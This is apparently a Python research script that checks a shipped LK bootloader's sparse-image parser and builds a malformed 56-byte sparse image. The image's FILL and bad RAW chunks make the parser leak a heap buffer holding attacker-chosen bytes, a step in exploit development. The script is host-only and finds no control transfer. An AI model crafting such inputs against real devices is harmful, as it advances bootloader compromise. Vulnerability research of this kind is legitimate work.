#!/usr/bin/env python3
"""Verify a zero-storage-callback sparse post-allocation heap-state shaper.

Host-only. This pins the shipped parser bytes and models one malformed sparse
input. It performs no device operation and proves no control transfer.
"""

from __future__ import annotations

import hashlib
import json
import struct
from pathlib import Path

BASE = 0x41E00000
MASK = 0xFFFFFFFF
LK = Path("../rea-analysis/lidar2022-lk-payload.bin")
OUT = Path(__file__).with_name("generated") / "lidar-sparse-postalloc-leak-shaping.json"
LK_SHA256 = "6d71f9b522bf2954f3a57137c9f5e0a8fad081dd3e618ee36b280d820cb13e01"

FIRST_FIT_START = 0x41E50FE8
FIRST_FIT_END = 0x41E5F1E0
BLOCK_SIZE = 0x40
FILL_WORD = 0x51515151


def cut(blob: bytes, start: int, end: int) -> bytes:
    return blob[start - BASE : end - BASE]


def require(blob: bytes, start: int, expected_hex: str, label: str) -> None:
    expected = bytes.fromhex(expected_hex)
    actual = cut(blob, start, start + len(expected))
    assert actual == expected, f"{label}: {actual.hex()} != {expected.hex()}"


def align_up(value: int, alignment: int) -> int:
    return (value + alignment - 1) & ~(alignment - 1)


def alloc_request(block_size: int) -> int:
    return ((block_size + 0x3F) & MASK) & ~0x3F


def allocator_block(request: int, alignment: int = 0x40) -> int:
    # Exact unsigned-32-bit arithmetic at 0x41e1e9b8..0x41e1e9d0.
    value = (request + 0xC) & MASK
    value = value if value > 0xB else 0xC
    value = (value + 3) & MASK
    value &= ~3
    if alignment:
        value = (value + max(alignment, 0x10)) & MASK
    return value


def candidate() -> bytes:
    header = struct.pack(
        "<IHHHHIIII",
        0xED26FF3A,
        1,
        0,
        28,
        12,
        BLOCK_SIZE,
        0,
        2,
        0,
    )
    # chunk_sz=0 makes the storage byte product and write iteration count zero,
    # while this parser still fills blk_sz&~3 bytes in its allocated scratch.
    fill = struct.pack("<HHIII", 0xCAC2, 0, 0, 16, FILL_WORD)
    # RAW requires total_sz == 12 + low32(blk_sz*chunk_sz). Declaring 13
    # makes this second chunk take the post-allocation early error return.
    raw_bad = struct.pack("<HHII", 0xCAC1, 0, 0, 13)
    return header + fill + raw_bad


def main() -> None:
    lk = LK.read_bytes()
    assert hashlib.sha256(lk).hexdigest() == LK_SHA256

    # Sparse scratch allocation and chunk dispatch.
    require(lk, 0x41E1E1F2, "e16840203f3121f03f0100f0e5ff834688b1", "scratch allocation")
    require(lk, 0x41E1E22E, "0e98294600f0d1fa76682e44079d0135079535463e46", "chunk cursor and count update")
    require(lk, 0x41E1E288, "1100000059000000a7ffffffe3000000", "chunk dispatch table")

    # RAW's malformed-total-size exit branches to the direct response epilogue,
    # not to the common scratch-free tail.
    require(lk, 0x41E1E298, "b2685044824202d05c48784445e7", "RAW total-size early exit")
    require(lk, 0x41E1E132, "11b0bde8f04ffef736bedde9", "direct response epilogue")
    require(lk, 0x41E1E3B6, "584611b0bde8f04f00f024bf", "common scratch-free tail")

    # FILL validates its 16-byte record, writes the repeated word to scratch,
    # computes zero write iterations for chunk_sz=0, and advances by four bytes.
    require(lk, 0x41E1E2F8, "6389b66804339e4202d04648784414e7", "FILL total-size validation")
    require(lk, 0x41E1E308, "e6685046d7f80080d946314603f01efc26f003010beb0103994502d049f8048bfae7", "FILL scratch loop")
    require(lk, 0x41E1E32A, "2e184ff0000ab5422ed0", "zero write-iteration skip")
    require(lk, 0x41E1E392, "043751e7", "FILL payload cursor advance")

    image = candidate()
    assert len(image) == 56
    assert struct.unpack_from("<I", image, 0)[0] == 0xED26FF3A
    assert struct.unpack_from("<I", image, 12)[0] == BLOCK_SIZE
    assert struct.unpack_from("<I", image, 16)[0] == 0
    assert struct.unpack_from("<I", image, 20)[0] == 2

    fill_type, _, fill_blocks, fill_total, fill_word = struct.unpack_from("<HHIII", image, 28)
    raw_type, _, raw_blocks, raw_total = struct.unpack_from("<HHII", image, 44)
    assert (fill_type, fill_blocks, fill_total, fill_word) == (0xCAC2, 0, 16, FILL_WORD)
    assert (raw_type, raw_blocks, raw_total) == (0xCAC1, 0, 13)

    request = alloc_request(BLOCK_SIZE)
    backing_bytes = allocator_block(request)
    scratch = align_up(FIRST_FIT_START + 0xC, 0x40)
    allocation_end = FIRST_FIT_START + backing_bytes
    fill_bytes = BLOCK_SIZE & ~3
    fill_end = scratch + fill_bytes
    storage_product = (BLOCK_SIZE * fill_blocks) & MASK
    write_iterations = 0 if storage_product == 0 else (storage_product + BLOCK_SIZE - 1) // BLOCK_SIZE
    raw_required_total = 12 + ((BLOCK_SIZE * raw_blocks) & MASK)

    assert request == 0x40
    assert backing_bytes == 0x8C
    assert scratch == 0x41E51000
    assert allocation_end == 0x41E51074
    assert FIRST_FIT_START < scratch < allocation_end <= FIRST_FIT_END
    assert fill_bytes == 0x40 and fill_end == 0x41E51040 <= allocation_end
    assert storage_product == 0 and write_iterations == 0
    assert raw_required_total == 12 and raw_total == 13

    report = {
        "classification": "host-only shipped-byte and exact parser/allocator arithmetic verification",
        "lk_sha256": LK_SHA256,
        "candidate": {
            "sha256": hashlib.sha256(image).hexdigest(),
            "file_bytes": len(image),
            "blk_sz": hex(BLOCK_SIZE),
            "total_blks": 0,
            "total_chunks": 2,
            "chunks": [
                {
                    "type": "FILL",
                    "chunk_sz": 0,
                    "total_sz": 16,
                    "fill_word": hex(FILL_WORD),
                    "ram_fill_bytes": hex(fill_bytes),
                    "storage_product_bytes": 0,
                    "storage_callback_count": 0,
                },
                {
                    "type": "RAW_INVALID_TOTAL_SIZE",
                    "chunk_sz": 0,
                    "declared_total_sz": raw_total,
                    "required_total_sz": raw_required_total,
                },
            ],
        },
        "heap_effect": {
            "first_fit_backing_start": hex(FIRST_FIT_START),
            "first_fit_end": hex(FIRST_FIT_END),
            "allocation_request": hex(request),
            "allocator_backing_bytes": hex(backing_bytes),
            "scratch_return": hex(scratch),
            "scratch_fill_end_exclusive": hex(fill_end),
            "allocation_end_exclusive": hex(allocation_end),
            "common_free_reached": False,
            "allocation_persists_after_parser_return": True,
        },
        "verdict": {
            "post_allocation_early_exit_bypasses_common_free": True,
            "scratch_leaked_across_parser_return": True,
            "leaked_bytes_controlled_by_fill_word": True,
            "storage_callback_count": 0,
            "allocation_fill_write_lengths_decoupled": True,
            "new_heap_state_shaper_found": True,
            "control_transfer_mechanism_found": False,
            "small_fill_failure_explained": False,
            "physical_execution_proved": False,
            "device_probe_justified": False,
        },
        "bounded_conclusion": (
            "The shipped sparse parser has a post-allocation malformed-RAW exit that returns through "
            "the direct response epilogue instead of the common scratch-free tail. A preceding valid "
            "zero-block FILL still writes blk_sz&~3 controlled bytes into scratch but executes zero "
            "storage callbacks. For blk_sz 0x40, the exact first-fit model allocates an ordinary 0x8c-byte "
            "backing block at 0x41e50fe8, returns 0x41e51000, fills 0x40 bytes, then leaks the allocation "
            "when the second chunk declares RAW total_sz 13 instead of 12. This is a verified persistent "
            "heap-state shaper outside the prior normal alloc/free-cycle model. It does not yet identify a "
            "control-sensitive consumer, prove control transfer or physical execution, or explain the "
            "lower callback rejection observed for earlier nonzero-write FILL runs. No device operation "
            "is justified by this host-only result."
        ),
    }
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text(json.dumps(report, indent=2) + "\n")
    print(f"LIDAR_SPARSE_POSTALLOC_LEAK_SHAPING_PASS report={OUT}")


if __name__ == "__main__":
    main()
